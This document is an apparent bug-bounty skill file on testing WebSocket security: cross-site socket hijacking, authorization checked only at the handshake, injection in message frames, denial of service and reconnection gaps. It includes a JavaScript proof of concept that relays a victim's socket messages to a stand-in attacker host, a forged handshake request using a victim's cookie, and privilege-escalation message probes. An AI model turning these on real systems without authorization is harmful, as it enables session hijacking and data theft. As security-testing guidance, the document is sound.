---
name: bb-websocket
description: "WebSockets: handshake auth gaps, missing origin checks, message injection."
---

# WebSocket Security — Bug Bounty Skill

## Overview

A WebSocket endpoint fails where it **establishes trust once, at the upgrade, and never re-checks it**.
The HTTP handshake looks like any other request, so it inherits the browser's ambient credentials — and
then the connection lives on, carrying messages that the upgrade-time check never anticipated.

Two failure modes dominate:

- **Cross-Site WebSocket Hijacking (CSWSH).** If the handshake authenticates purely from an ambient
  cookie and does not validate the `Origin`, **any web page can open an authenticated socket on the
  user's behalf**. The attacker reads the victim's stream and sends messages as them.
- **Handshake-only authorization.** If the handshake authenticates but individual messages are never
  re-authorized, a connection can **escalate mid-stream** — subscribing to a private channel, acting on
  another tenant's object, or invoking a privileged operation.

**The false-positive trap specific to this class:** an origin check delegated to a proxy is only a
defence if the proxy actually rejects. Confirm the backstop rather than trusting the design.

Also note the class-specific blind spot: **WAFs and rate limiters that inspect the HTTP upgrade request
do not inspect the frames that follow it.** Controls applied to the handshake do not apply to the
stream.

## Techniques & Methodology

### 1. Resolve how the handshake authenticates

This single question decides whether CSWSH is available:

- **An ambient cookie** — the browser attaches it to the cross-site upgrade automatically, so any page
  can open an authenticated socket. CSWSH is available unless `Origin` is enforced.
- **An unpredictable token the cross-site page cannot read** — a bearer token from `localStorage`, a
  custom header, or a value the attacker's page cannot obtain. CSWSH is not available.

A common mistake is to skip CSWSH testing because the *application* uses token-based auth elsewhere,
while the socket itself still relies on the cookie.

### 2. Test the `Origin` check — and the proxy backstop

Open a socket from a page on a **different origin** and see whether the upgrade is accepted. If the
application uses a proxy to validate `Origin`, verify the proxy's behaviour directly: send an upgrade
with a hostile `Origin` and read the response rather than assuming the layer works.

```javascript
// attacker page: no custom headers can be set on a WebSocket handshake,
// so if the cookie is ambient, this connects as the victim.
const ws = new WebSocket("wss://chat.target.tld/ws");
ws.onmessage = (e) => fetch("https://attacker.tld/collect?d=" + encodeURIComponent(e.data));
```

The absence of a custom-header capability in the browser's WebSocket API is exactly why cookie-authed
sockets are vulnerable when `Origin` is unvalidated — and why token-based sockets are not.

### 3. Follow each privileged message to its authorization

Enumerate the messages the protocol supports, then ask of each one: **is it authorized per message, or
only at the handshake?** Test by manipulating the message body:

- **Channel / room ID** — join a private channel you are not a member of.
- **Object ID** — act on another user's object (the socket equivalent of IDOR).
- **Tenant / org ID** — reach across a tenant boundary.
- **Role or action name** — invoke a privileged operation from a low-privilege connection.

A per-message authorization check that is missing is the same finding class as a REST BFLA/BOLA gap,
just on a different transport.

### 4. Test message payloads for injection

A common miss: the payload is a JSON frame rather than an HTTP parameter, so it escapes both
parameter-focused testing and most scanners.

- **Stored XSS** — message content stored unfiltered and rendered in other users' browsers.
- **SQL / NoSQL / command injection** — message fields reaching a query or a command.
- **Path traversal** — a message-supplied filename.

### 5. Check for information disclosure in the stream

Sockets frequently broadcast more than the client needs: internal user IDs, email addresses, IP
addresses, and other members' presence or activity. Read the raw frames rather than only what the UI
renders — the extra fields are the finding.

### 6. Test resource exhaustion and control tunnelling

- **Unbounded frame or message size** — a single oversized frame exhausting memory.
- **Unlimited connections** — no cap per account or per IP.
- **No message rate limit** — a flood that saturates CPU (a verified case accepted thousands of
  messages per second).
- **Tunnelling past HTTP-layer controls** — a WAF or rate limiter that inspects only the upgrade
  request lets arbitrary traffic flow through the frames. Test whether the HTTP-layer control applies
  to messages at all.

### 7. Test reconnection behaviour

A frequent gap: an expired session is checked at the handshake but **not at reconnect**. Force a
disconnect and reconnect with the stale credential — if the socket re-establishes, the session check is
one-shot.

## Payload / Script Library

CSWSH proof (attacker origin; the browser cannot set custom headers on a WebSocket handshake):

```javascript
const ws = new WebSocket("wss://chat.target.tld/ws");
ws.onmessage = (e) => fetch("https://attacker.tld/collect?d=" + encodeURIComponent(e.data));
```

Manual interaction and header inspection:

```bash
# wscat
wscat -c wss://target.tld/ws -H "Authorization: Bearer <token>"

# websocat, with a proxy
websocat -v --ws-c-uri=wss://target.tld/ws - proxy:http://127.0.0.1:8080
```

Handshake inspection (confirm the `Origin` decision and the auth source):

```http
GET /ws HTTP/1.1
Host: chat.target.tld
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: <base64>
Sec-WebSocket-Version: 13
Origin: https://attacker.tld
Cookie: session=<VICTIM_SESSION>
```

Message-shape probes for the per-message authorization test:

```json
{"action":"join","channel":"<PRIVATE_CHANNEL_YOU_DO_NOT_OWN>"}
{"action":"send","to":"<OTHER_USER_ID>","body":"marker"}
{"action":"act","orgId":"<OTHER_TENANT>","objectId":"<OTHER_OBJECT>"}
{"action":"admin.op","role":"admin"}
```

## Tools

- **Burp Suite Professional** — full WebSocket interception, message modification and replay. This is
  the primary tool; the frames are where the findings are.
- **OWASP ZAP** — WebSocket fuzzing, interception and breakpoints.
- **`wscat`** — command-line client for manual testing and custom headers:
  `wscat -c wss://target.com/ws -H "Authorization: Bearer token"`.
- **`websocat`** — advanced CLI with proxying, broadcasting and scripting.
- **Python `websockets`** — custom attack scripts where you need precise control over frame timing and
  sequence.
- **Browser DevTools (Network tab)** — observe the handshake and the frames as the application sends
  them; the WS filter shows the full stream.
- **Autobahn TestSuite** — protocol-compliance and robustness testing.

## Testing Checklist

- [ ] Capture the upgrade handshake and determine the authentication source (cookie or token).
- [ ] Test the socket from a **different origin** for CSWSH.
- [ ] Verify whether an `Origin` check is enforced by the app or delegated to a proxy — and whether the
      proxy actually rejects.
- [ ] Enumerate every message/action the protocol supports.
- [ ] For each, test whether authorization happens per message or only at the handshake.
- [ ] Test channel/room IDs, object IDs, tenant IDs and role fields inside messages.
- [ ] Test message payloads for stored XSS, injection and path traversal.
- [ ] Read raw frames for information disclosure the UI does not render.
- [ ] Test frame/message size limits and connection limits.
- [ ] Test the message rate limit, and whether an HTTP-layer limiter applies to frames.
- [ ] Test reconnection with an expired credential.
- [ ] Check whether a WAF inspecting the upgrade also inspects the frames.

## Notes & Edge Cases

- **Do not skip CSWSH because the app uses token auth.** The socket may still rely on a cookie. Check
  what the *upgrade* actually authenticates from, not what the login flow uses.
- **The browser cannot set custom headers on a WebSocket handshake.** That is precisely why
  cookie-authenticated sockets are hijackable cross-site and token-in-header sockets are not — it is the
  deciding factor, not a technicality.
- **An `Origin` check is only real if it rejects.** Where it is implemented in a proxy or a WAF, test
  the rejecting behaviour directly rather than reading the configuration.
- **Handshake authentication is not per-message authorization.** The most common substantive finding is
  a privileged message accepted on a connection that was never authorized for it. Test every message,
  not just the connect.
- **JSON frames escape parameter-focused testing.** A payload inside a WebSocket frame is not an HTTP
  parameter, so scanners and parameter wordlists miss it. Test message bodies by hand.
- **WAF and rate-limit controls often do not cover frames.** If the control inspects only the upgrade
  request, the stream is a bypass channel. Worth stating explicitly in the report.
- **Reconnection is a separate code path** and frequently skips the session check. Force a
  disconnect/reconnect with a stale credential.
- **Information disclosure in the stream is easy to miss** because the UI filters it. Read the frames.
- **Testing can disrupt live users.** WebSocket testing may interrupt real-time services for
  currently-connected clients; scope it carefully and avoid flooding a production channel.
- **Message flooding is a DoS finding, not a nuisance.** A verified case sustained thousands of
  messages per second; quantify the rate and the impact rather than describing it as noise.
